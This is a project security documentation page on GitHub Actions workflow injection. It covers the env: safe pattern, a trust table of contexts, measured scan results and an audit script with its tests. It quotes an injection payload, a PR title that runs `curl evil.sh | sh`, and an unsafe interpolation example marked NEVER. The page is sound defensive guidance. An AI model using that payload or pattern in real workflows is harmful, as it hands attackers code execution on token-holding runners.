---
version: 0.8.6
permalink: /security/workflow-injection
layout: default
title: Workflow injection
description: A run block never interpolates a pull-request value. This page states the class, the safe pattern, the measured tree and the scan that fails on a hit.
nav_order: 127
---

{% raw %}

# Workflow injection

A `${{ ... }}` written inside a `run:` block is not a variable. GitHub substitutes the value into the SCRIPT TEXT before the shell parses it, so quoting does not help. A pull request title of `"; curl evil.sh | sh; #` becomes shell syntax on a runner that holds a token. The pattern is called a pwn request, and it reads like a debug echo in review:

```yaml
# NEVER: the title becomes script text
- run: echo "${{ github.event.pull_request.title }}"
```

## The rule

A value from outside the workflow source goes into `env:`. The script reads the shell variable.

```yaml
- name: echo the title
  env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: printf '%s\n' "$PR_TITLE"
```

The value now crosses into the shell as data. No `${{` remains in the script text, so no value can become syntax.

## What is trusted

A context is trusted only when the workflow source is the author of the value.

| Class | Contexts | Effect |
|---|---|---|
| untrusted | `github.event.*` except the enumerated fields, `github.head_ref`, `steps.*.outputs.*`, `needs.*.outputs.*`, `env.*` read as an expression | the scan FAILS |
| review | `github.base_ref`, `github.ref`, `github.ref_name`, `github.sha`, `github.repository`, `github.actor`, `inputs.*`, `secrets.*` | printed on every run, not a failure |
| safe | a literal, `matrix.*` from a literal matrix block, `github.event_name`, `github.event.action`, `github.event.ref_type` | nothing |

`github.event_name`, `github.event.action` and `github.event.ref_type` are safe because GitHub fills them from a fixed set. A title, a body, a branch name and a ref are text, so they are not.

A matrix is trusted only when its block is written in the workflow. A matrix built with `fromJSON(needs.plan.outputs.shards)` carries data, so its entries are untrusted.

An output is untrusted because an earlier step wrote it. A step that echoed a pull request title makes the output attacker text, and the workflow cannot tell the two apart.

## What was measured

The current scan reads 7 workflows and 130 `run:` blocks. Six expressions sit inside a `run:` block:

| Site | Expression | Class |
|---|---|---|
| `.github/workflows/test.yml:958` | `${{ github.base_ref }}` | review |
| `.github/workflows/test.yml:695`, `.github/workflows/test.yml:696`, `.github/workflows/test.yml:741`, `.github/workflows/test.yml:742`, `.github/workflows/test.yml:815`, `.github/workflows/test.yml:816`, `.github/workflows/test.yml:904`, `.github/workflows/test.yml:905`, `.github/workflows/test.yml:1153`, `.github/workflows/test.yml:1154` | `${{ matrix.shard }}` | safe, the matrix is literal |

The remaining expressions are metadata, `env:` values, and job paths, not script text. The tree carries no untrusted interpolation today and one review note. `github.base_ref` is the pull request base branch, which a pull request author cannot set, so it is not author text. It is still listed: `env:` is the better route for every value a collaborator can name.

## The scan

`scripts/workflow-injection-audit.js` reads every file under `.github/workflows/`, takes each `run:` block (inline, folded `>` and literal `|` scalar, with the real line number of every line) and classifies every expression it finds there.

```bash
node scripts/workflow-injection-audit.js                 # this tree, exit 1 on a hit
node scripts/workflow-injection-audit.js --json          # machine output
node scripts/workflow-injection-audit.js --target <dir>  # another tree
```

A hit prints `file:line`, the expression and the class:

```text
FAIL .github/workflows/probe.yml:8: ${{ github.event.pull_request.title }} (github.event.pull_request is PR-writable text)
```

Exit is 0 when no untrusted interpolation exists, 1 on a hit, 2 when the workflow directory cannot be read. A missing directory is a read error, never a clean tree.

## What the pins grade

`tests/workflow-injection.test.js` has 12 pins. Seven flip when only the untrusted branch of `classify()` is disabled: the classic inline line, a multi-line `|` block that must name the expression line, a folded `>` block, an `env.*` expression, a computed matrix, a step and job output, and the CLI exit code. Five are controls that pass in both directions, because a scanner that flags everything fails the same set: the clean tree, the `env:` safe pattern, an enumerated event field, a review level value and the census.

The census pin reads every workflow file and compares its own run block count with the scan, so a workflow added without the scan is visible.

## What this does not cover

- A script that reads `"$(cat untrusted-file)"` is not an interpolation, and this scan does not grade shell logic.
- A value passed through `env:` is safe only if the script quotes it. The scan answers the substitution class, not shell quoting.
- A third party action receives its `with:` inputs as data. This page is about the script text of a `run:` block.

{% endraw %}
